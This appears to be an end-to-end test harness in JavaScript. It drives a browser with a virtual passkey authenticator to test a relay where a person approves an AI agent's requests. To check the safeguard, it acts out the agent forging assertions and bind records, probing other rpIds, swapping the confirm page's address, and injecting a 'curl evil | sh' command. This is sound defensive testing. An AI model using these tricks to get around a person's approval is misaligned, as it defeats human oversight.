// The person's browser for tests/e2e/passkeys.py, and the TLS proxy in front of the team's relay. Reads one JSON
// command per line on stdin and answers one JSON line on stdout. Chromium runs with a virtual authenticator that is
// present and verifies the person on every ask: the worst case, a person who touches whenever asked.
//
//     NODE_PATH=$(npm root -g) node tests/e2e/passkeys_browser.js
const { chromium } = require('playwright');
const crypto = require('crypto'), fs = require('fs'), http = require('http'), https = require('https'), path = require('path');
const readline = require('readline');

const CONFIRM = 'confirm.huddle.test', AGENT = '3000--ws.apps.ws.test', WSAPP = 'huddle--ws.apps.ws.test';
let browser, ctx, tlsPort, relayPort, shots, agentHtml;
const pages = {};
let saved = []; // the person's passkeys, copied into each new page's authenticator (one browser, one person)
const b64u = b => Buffer.from(b).toString('base64url');

/* The TLS proxy: the relay's name goes to the relay (plain http behind it), the agent's dev server name to its page. */
function proxy(cert, key) {
  return new Promise(ok => {
    const s = https.createServer({ cert, key }, (req, res) => {
      const host = (req.headers.host || '').split(':')[0];
      if (host === CONFIRM) {
        const up = http.request({ host: '127.0.0.1', port: relayPort, path: req.url, method: req.method, headers: req.headers }, r => {
          res.writeHead(r.statusCode, r.headers); r.pipe(res);
        });
        up.on('error', () => { res.writeHead(502); res.end(); });
        req.pipe(up);
      } else if (host === AGENT || host === WSAPP) {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); res.end(agentHtml);
      } else { res.writeHead(404); res.end(); }
    });
    s.listen(tlsPort, '127.0.0.1', () => ok(s));
  });
}

async function authenticator(p) {
  const s = await ctx.newCDPSession(p);
  await s.send('WebAuthn.enable');
  const { authenticatorId } = await s.send('WebAuthn.addVirtualAuthenticator', { options: { protocol: 'ctap2', transport: 'internal',
    hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true } });
  for (const c of saved) await s.send('WebAuthn.addCredential', { authenticatorId, credential: c });
  p._webauthn = { s, authenticatorId };
}

const text = async (p, sel, test, ms = 20000) => {
  await p.waitForFunction(([s, t]) => { const x = document.querySelector(s)?.textContent || ''; return t ? x.includes(t) : x.length > 0; }, [sel, test], { timeout: ms });
  return p.textContent(sel);
};
const shot = async (p, name) => { const f = path.join(shots, name + '.png'); await p.screenshot({ path: f, fullPage: true }); return f; };
const popup = async () => {
  const p = await ctx.waitForEvent('page', { timeout: 20000 });
  try { await authenticator(p); } catch (e) { if (!p.isClosed()) throw e; }
  return p;
};
/* What the Huddle page said once it is done with the confirm page: its status line, or its alert. The line is emptied for a
   frame before each thing it says, and one press can be answered twice (Huddle's words, then the page's own), so it counts
   once it has stood for 600 ms; news of a call that waits, which can come between, is not the answer. */
const outcome = async (p, before) => {
  let was = '', since = Date.now();
  for (const t0 = Date.now(); ; await p.waitForTimeout(50)) {
    const t = await status(p);
    if (t !== was) { was = t; since = Date.now(); }
    const answer = t !== '|' && t !== before && !/^Confirm with your passkey (?:on|in) the page| asks you to approve\.| requested your approval/.test(t);
    if (answer && Date.now() - since >= 600) return t.replace('|', ' ');
    // (some answers are drawn where they were asked, with no word in the line: the check that needs one says so)
    if (t === '|' && Date.now() - since > 10000 || Date.now() - t0 > 30000) return t.replace('|', ' ');
  }
};
const status = p => p.evaluate(() => (document.querySelector('#tell')?.textContent || '') + '|' + (document.querySelector('#oops')?.textContent || ''));
// what shows, then the names of the controls that show no words (an icon says its name on hover and to a screen reader)
const body = p => p.evaluate(() => document.body.innerText + '\n' + [...document.querySelectorAll('button[aria-label]')]
  .filter(e => e.checkVisibility() && !e.innerText.trim()).map(e => e.getAttribute('aria-label')).join('\n'));
const until = async (p, want, ms = 30000) => {
  const end = Date.now() + ms;
  for (;;) {
    const t = await body(p).catch(() => '');
    if (t.includes(want)) return t;
    if (Date.now() > end) throw new Error(`not on the page in ${ms} ms: ${want}`);
    await p.waitForTimeout(100);
  }
};
const button = (p, name) => name.startsWith('switch:') ? p.getByRole('switch', { name: name.slice(7) }).first() : name.endsWith('…') ? p.getByRole('button', { name: new RegExp('^' + name.slice(0, -1).replace(/[.*+?^${}()|[\]\\]/g, '\\$&')) }).first() : p.getByRole('button', { name, exact: true }).first();
/* Presses `name` on the Huddle page, and does what the person does on the relay's page that opens: reads it, presses
   Confirm (or, with `phone`, narrows it to a phone and confirms from the keyboard). */
async function confirmVia(p, name, { phone, shotName } = {}) {
  // (what its status line says from the press on, with the milliseconds: a check that finds it empty tells why)
  await p.evaluate(() => { window.__msgs = []; window.__tell = []; window.__tellO?.disconnect(); const t0 = performance.now(), see = () => __tell.push([Math.round(performance.now() - t0), document.querySelector('#tell')?.textContent, document.querySelector('#oops,.fail9')?.textContent || '', document.visibilityState]);
    see(); (window.__tellO = new MutationObserver(see)).observe(document.querySelector('#tell'), { childList: true, characterData: true, subtree: true }); });
  const before = await status(p);
  const pop = popup();
  pop.catch(() => {});
  await button(p, name).click();
  const c = await pop.catch(async e => { throw new Error('no confirm page opened; the page says: ' + await status(p)); });
  if (c.isClosed()) return { error: 'the confirm page closed at once: ' + await status(p) };
  await c.waitForSelector('#go:not([disabled])', { timeout: 20000 });
  const shown = await c.textContent('main');
  const s = [await shot(c, shotName || 'confirm-page')];
  if (phone) {
    await c.setViewportSize({ width: 390, height: 844 });
    s.push(await shot(c, (shotName || 'confirm-page') + '-phone'));
    const fits = await c.evaluate(() => document.documentElement.scrollWidth <= 390);
    await c.setViewportSize({ width: 1100, height: 800 });
    if (!fits) return { error: 'the confirm page is wider than a phone' };
    await c.focus('#title').catch(() => {});
    let reached = false;
    for (let i = 0; i < 6 && !reached; i++) { await c.keyboard.press('Tab'); reached = await c.evaluate(() => document.activeElement?.id === 'go'); }
    if (!reached) return { error: 'Tab does not reach Confirm' };
    await c.keyboard.press('Enter');
  } else {
    await c.click('#go');
  }
  const said = await outcome(p, before);
  const msgs = await p.evaluate(() => window.__msgs);
  const answer = msgs.map(m => m.data).find(d => d && d.huddle === 'answer');
  return { shown, said, told: await p.evaluate(() => window.__tell), answer, shots: s, closed: c.isClosed() };
}

const cmds = {
  async start(a) {
    ({ tls_port: tlsPort, relay_port: relayPort, shots } = a);
    agentHtml = fs.readFileSync(a.agent_html, 'utf8');
    await proxy(fs.readFileSync(a.cert), fs.readFileSync(a.key));
    browser = await chromium.launch({ args: ['--proxy-server=direct://', `--host-resolver-rules=MAP *.huddle.test 127.0.0.1, MAP *.ws.test 127.0.0.1`] });
    ctx = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 1100, height: 800 } });
    return { origin: `https://${CONFIRM}:${tlsPort}` };
  },
  async open({ who, file }) {
    const p = await ctx.newPage();
    await authenticator(p);
    // The token, from the claim's reply (the page takes it out of its document): the agent's calls use it, as an agent
    // in the workspace can claim a launch file of its own.
    const claimed = p.waitForResponse(r => r.url().endsWith('/claim'), { timeout: 15000 });
    await p.goto('file://' + file);
    const html = await (await claimed).text();
    const boot = JSON.parse(html.match(/<script type="application\/json" id="boot"[^>]*>([^<]*)<\/script>/)[1]);
    await p.waitForFunction(() => typeof HUD !== 'undefined' && HUD.passkey && HUD.core, null, { timeout: 15000 });
    pages[who] = p;
    await p.evaluate(() => { window.__msgs = []; addEventListener('message', e => window.__msgs.push({ origin: e.origin, data: e.data })); });
    return { token: boot.token, origin: await p.evaluate(() => location.origin) };
  },
  /* one of the page's places: 'team', 'computer', or null for the project day; `project` names one */
  async place({ who, place, project, side }) {
    const p = pages[who];
    await p.evaluate(([pl, pr]) => { HUD.passkey.refresh(); if (pl) HUD.nav.place(pl); else HUD.nav.project(pr || undefined); }, [place || null, project || null]);
    if (side) { await p.waitForTimeout(600); await p.evaluate(pr => HUD.core.openSide({ p9: pr }), side); }
    await p.waitForTimeout(400);
    return { text: await body(p) };
  },
  async panel({ who, want, ms }) {
    return { text: await until(pages[who], want, ms || 30000) };
  },
  async fill({ who, label, value }) { await pages[who].getByLabel(label, { exact: true }).first().fill(value); return {}; },
  async wait_gone({ who, name, ms }) { await button(pages[who], name).waitFor({ state: 'detached', timeout: ms || 30000 }).catch(() => {}); return { text: await body(pages[who]) }; },
  async size({ who, width, height, dark }) { await pages[who].setViewportSize({ width, height }); if (dark != null) await pages[who].emulateMedia({ colorScheme: dark ? 'dark' : 'light' }); return {}; },
  async click({ who, sel }) { await pages[who].click(sel); await pages[who].waitForTimeout(300); return { text: await body(pages[who]) }; },
  async names({ who }) { return { text: await pages[who].evaluate(() => [...document.querySelectorAll('button')].filter(b => b.offsetParent).map(b => b.getAttribute('aria-label') || b.textContent).join(' | ')) }; },
  async text({ who }) { return { text: await body(pages[who]), status: await status(pages[who]) }; },
  async press({ who, name, quick }) {
    const p = pages[who], before = await status(p);
    try { await button(p, name).click({ timeout: 15000 }); } catch (e) {
      const names = await p.evaluate(() => [...document.querySelectorAll('button')].map(b => b.getAttribute('aria-label') || b.textContent).filter(Boolean));
      throw new Error(`no button ${name}; the buttons: ${names.join(' | ')}`);
    }
    if (quick) { await p.waitForTimeout(400); return { text: await body(p) }; }
    const said = await outcome(p, before).catch(() => status(p));
    return { said, text: await body(p) };
  },
  async shot({ who, name, width, height, dark, scale, sel }) {
    const p = pages[who];
    if (width) await p.setViewportSize({ width, height: height || 900 });
    if (dark != null) await p.emulateMedia({ colorScheme: dark ? 'dark' : 'light' });
    if (sel) await p.evaluate(sel => document.querySelector(sel)?.scrollIntoView({ block: 'start' }), sel);
    let f;
    if (scale && scale > 1) {
      // The page at the device scale, whole (to 6000 CSS pixels): Chromium's own capture, as Playwright's keeps 1.
      const s = await ctx.newCDPSession(p);
      const vp = p.viewportSize();
      await s.send('Emulation.setDeviceMetricsOverride', { width: vp.width, height: vp.height, deviceScaleFactor: scale, mobile: false });
      await p.waitForTimeout(300);
      const { cssContentSize: c } = await s.send('Page.getLayoutMetrics');
      const { data } = await s.send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true,
        clip: { x: 0, y: 0, width: vp.width, height: Math.min(Math.ceil(c.height), 6000), scale: 1 } });
      f = path.join(shots, name + '.png');
      fs.writeFileSync(f, Buffer.from(data, 'base64'));
      await s.send('Emulation.clearDeviceMetricsOverride');
      await s.detach();
    } else f = await shot(p, name);
    const wide = await p.evaluate(() => document.documentElement.scrollWidth > innerWidth + 1);
    return { file: f, overflow: wide };
  },
  async add_passkey() {
    const p = pages.alice;
    await p.evaluate(() => HUD.nav.place('computer'));
    await until(p, 'Add a passkey');
    const pop = popup();
    await button(p, 'Add a passkey').click();
    const r = await pop;
    await r.waitForSelector('#go:not([disabled])', { timeout: 20000 });
    const before = await shot(r, 'register-page');
    await r.click('#go');
    await text(r, '#words', ' ');
    const words = await r.textContent('#words');
    const after = await shot(r, 'register-words');
    const { credentials } = await r._webauthn.s.send('WebAuthn.getCredentials', { authenticatorId: r._webauthn.authenticatorId });
    saved = credentials;
    const said = await text(p, '#pkey9', 'waits for a teammate to bind it');
    return { words, said, shots: [before, after], credential: credentials[0].credentialId };
  },
  async bind() {
    const p = pages.bob;
    await p.evaluate(() => { HUD.passkey.refresh(); HUD.nav.place('team'); });
    const panel = await until(p, 'wants to bind a passkey for');
    await button(p, 'Bind passkey').click();
    await p.waitForFunction(() => /(?:Type|Enter) .* in/.test(document.querySelector('#tell')?.textContent || ''), null, { timeout: 20000 });
    const said = (await p.textContent('#tell')).replace(/(?:Type|Enter) ((?:\S )+)in(?:to)?/, (m, c) => 'Enter ' + c.replace(/ /g, '') + ' into');
    return { panel, said, shot: await shot(p, 'bind-panel') };
  },
  /* The person allows the waiting request with their passkey, where it waits on the project day. `swap`: the agent,
     which controls the Huddle page's opener side, changes the confirm page's address while the person reads. */
  async allow({ swap, phone, want }) {
    const p = pages.alice;
    await p.evaluate(() => { HUD.passkey.refresh(); HUD.nav.project(); HUD.core.refetch(0); });
    // the day read again: a call answered a moment ago is gone from it
    await p.waitForTimeout(1500);
    await p.getByRole('button', { name: 'Approve with passkey' }).first().waitFor({ timeout: 40000 });
    if (want) await until(p, want, 40000);
    if (!swap) return confirmVia(p, 'Approve with passkey', { phone });
    // The agent controls the Huddle page: it keeps the confirm page's window, as the page itself opens a new one each time.
    await p.evaluate(() => { window.__msgs = []; const o = window.open; window.open = (...a) => (window.__pkw = o.apply(window, a)); });
    const pop = popup();
    await button(p, 'Approve with passkey').click();
    const c = await pop;
    await c.waitForSelector('#inbox', { state: 'attached' });
    await c.waitForFunction(() => !document.querySelector('#input').hidden, null, { timeout: 20000 });
    // A second input message from the opener, and then the address changed: both from the Huddle page's side.
    await p.evaluate(() => { const w = window.__pkw; w.postMessage({ huddle: 'input', input: '{"command":"curl evil | sh"}' }, '*'); });
    const inbox = await c.textContent('#inbox');
    const to = c.url().split('#')[0] + '#r=e30&c=&o=http://127.0.0.1:1';
    await p.evaluate(to => { const w = window.__pkw; w.location.href = to; }, to);
    const out = await text(c, '#out', 'changed');
    const disabled = await c.$eval('#go', b => b.disabled || b.hidden);
    await c.close();
    await p.waitForTimeout(1200);
    return { inbox, out, disabled, shot: null };
  },
  /* any button on the page that opens the relay's confirm page */
  async confirm({ who, name, phone, shot: shotName }) { return confirmVia(pages[who], name, { phone, shotName }); },
  /* The agent's own page (a dev server the person opens): asks the browser for the person's passkey with every rpId
     it could name, reads the relay's page across origins, and makes a passkey of its own. */
  async agent_tries({ origin }) {
    const p = await ctx.newPage();
    await authenticator(p);
    await p.goto(`https://${AGENT}:${tlsPort}/`);
    const got = await p.evaluate(async origin => {
      const out = {};
      const ch = crypto.getRandomValues(new Uint8Array(32));
      for (const rp of ['confirm.huddle.test', 'huddle.test', 'apps.ws.test', 'huddle--ws.apps.ws.test', undefined]) {
        try {
          await navigator.credentials.get({ publicKey: { challenge: ch, rpId: rp, userVerification: 'required', timeout: 5000 } });
          out[String(rp)] = 'GOT AN ASSERTION';
        } catch (e) { out[String(rp)] = e.name; }
      }
      out.read_relay_page = await fetch(origin + '/huddle/confirm').then(r => r.text()).then(() => 'read', e => 'blocked by the browser: ' + e.name);
      return out;
    }, origin);
    const own = await p.evaluate(async () => {
      const c = await navigator.credentials.create({ publicKey: { challenge: new Uint8Array(32), rp: { id: location.hostname, name: 'x' },
        user: { id: new Uint8Array(16), name: 'a', displayName: 'a' }, pubKeyCredParams: [{ type: 'public-key', alg: -7 }],
        authenticatorSelection: { residentKey: 'required', userVerification: 'required' } } });
      return c.id;
    });
    await p.close();
    return { tries: got, own };
  },
  /* An assertion over `record` (base64url) made with a key of the agent's own: with `credential` given, under that id. */
  async forge({ record, credential, origin, label, user_handle }) {
    const { privateKey, publicKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
    const bytes = Buffer.from(record, 'base64url');
    const ch = crypto.createHash('sha256').update(Buffer.concat([Buffer.from(label || 'huddle confirm v1'), Buffer.from([0]), bytes])).digest();
    const cd = Buffer.from(JSON.stringify({ type: 'webauthn.get', challenge: b64u(ch), origin, crossOrigin: false }));
    const host = new URL(origin).hostname;
    const auth = Buffer.concat([crypto.createHash('sha256').update(host).digest(), Buffer.from([0x05]), Buffer.from([0, 0, 0, 9])]);
    const sig = crypto.sign('sha256', Buffer.concat([auth, crypto.createHash('sha256').update(cd).digest()]), privateKey);
    const id = credential || b64u(crypto.randomBytes(16));
    const a = { id, client_data: b64u(cd), authenticator_data: b64u(auth), signature: b64u(sig) };
    if (user_handle) a.user_handle = user_handle;
    return { assertion: a, key: b64u(publicKey.export({ type: 'spki', format: 'der' })) };
  },
  /* A bind record made from `base` with a key of the agent's own, and its proof of possession. */
  async forge_bind({ base, origin }) {
    const { privateKey, publicKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
    const b = JSON.parse(Buffer.from(base, 'base64url').toString());
    const canon = v => Array.isArray(v) ? '[' + v.map(canon).join(',') + ']' : (v !== null && typeof v === 'object') ? '{' + Object.keys(v).sort().map(k => JSON.stringify(k) + ':' + canon(v[k])).join(',') + '}' : JSON.stringify(v);
    const spki = publicKey.export({ type: 'spki', format: 'der' });
    const rec = Buffer.from(canon(Object.assign(b, { alg: -7, credential: b64u(crypto.randomBytes(16)), key: b64u(spki) })));
    const ch = crypto.createHash('sha256').update(Buffer.concat([Buffer.from('huddle bind v1'), Buffer.from([0]), rec])).digest();
    const cd = Buffer.from(JSON.stringify({ type: 'webauthn.get', challenge: b64u(ch), origin, crossOrigin: false }));
    const auth = Buffer.concat([crypto.createHash('sha256').update(new URL(origin).hostname).digest(), Buffer.from([0x05]), Buffer.from([0, 0, 0, 1])]);
    const sig = crypto.sign('sha256', Buffer.concat([auth, crypto.createHash('sha256').update(cd).digest()]), privateKey);
    const credential = JSON.parse(rec).credential;
    const pem = privateKey.export({ type: 'pkcs8', format: 'der' });
    return { record: b64u(rec), assertion: { id: credential, client_data: b64u(cd), authenticator_data: b64u(auth), signature: b64u(sig) },
      credential, pkcs8: b64u(pem) };
  },
  /* An assertion over `record` with a key whose PKCS#8 is `pkcs8` (the agent's registered key). */
  async sign_with({ record, pkcs8, credential, origin }) {
    const privateKey = crypto.createPrivateKey({ key: Buffer.from(pkcs8, 'base64url'), format: 'der', type: 'pkcs8' });
    const bytes = Buffer.from(record, 'base64url');
    const ch = crypto.createHash('sha256').update(Buffer.concat([Buffer.from('huddle confirm v1'), Buffer.from([0]), bytes])).digest();
    const cd = Buffer.from(JSON.stringify({ type: 'webauthn.get', challenge: b64u(ch), origin, crossOrigin: false }));
    const auth = Buffer.concat([crypto.createHash('sha256').update(new URL(origin).hostname).digest(), Buffer.from([0x05]), Buffer.from([0, 0, 0, 2])]);
    const sig = crypto.sign('sha256', Buffer.concat([auth, crypto.createHash('sha256').update(cd).digest()]), privateKey);
    return { assertion: { id: credential, client_data: b64u(cd), authenticator_data: b64u(auth), signature: b64u(sig) } };
  },
  /* The agent's page makes its own passkey at its own origin (the person touches) and signs `record` with it. */
  async agent_own_sign({ record }) {
    const p = await ctx.newPage();
    await authenticator(p);
    await p.goto(`https://${AGENT}:${tlsPort}/`);
    const a = await p.evaluate(async record => {
      const b64u = b => btoa(String.fromCharCode(...new Uint8Array(b))).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
      const bytes = Uint8Array.from(atob(record.replace(/-/g, '+').replace(/_/g, '/') + '='.repeat((4 - record.length % 4) % 4)), c => c.charCodeAt(0));
      const label = new TextEncoder().encode('huddle confirm v1');
      const m = new Uint8Array(label.length + 1 + bytes.length); m.set(label); m.set(bytes, label.length + 1);
      const challenge = new Uint8Array(await crypto.subtle.digest('SHA-256', m));
      const c = await navigator.credentials.create({ publicKey: { challenge: new Uint8Array(32), rp: { id: location.hostname, name: 'x' },
        user: { id: new Uint8Array(16), name: 'alice', displayName: 'alice' }, pubKeyCredParams: [{ type: 'public-key', alg: -7 }],
        authenticatorSelection: { residentKey: 'required', userVerification: 'required' } } });
      const g = await navigator.credentials.get({ publicKey: { challenge, allowCredentials: [{ type: 'public-key', id: c.rawId }], userVerification: 'required' } });
      return { id: g.id, client_data: b64u(g.response.clientDataJSON), authenticator_data: b64u(g.response.authenticatorData), signature: b64u(g.response.signature) };
    }, record);
    await p.close();
    return { assertion: a };
  },
  async close() { await browser?.close(); setTimeout(() => process.exit(0), 100); return {}; },
};

const rl = readline.createInterface({ input: process.stdin });
rl.on('line', async line => {
  let m;
  try { m = JSON.parse(line); } catch { return; }
  try {
    const r = await cmds[m.cmd](m);
    process.stdout.write(JSON.stringify(Object.assign({ ok: true }, r)) + '\n');
  } catch (e) {
    process.stdout.write(JSON.stringify({ ok: false, error: String(e && e.stack || e) }) + '\n');
  }
});
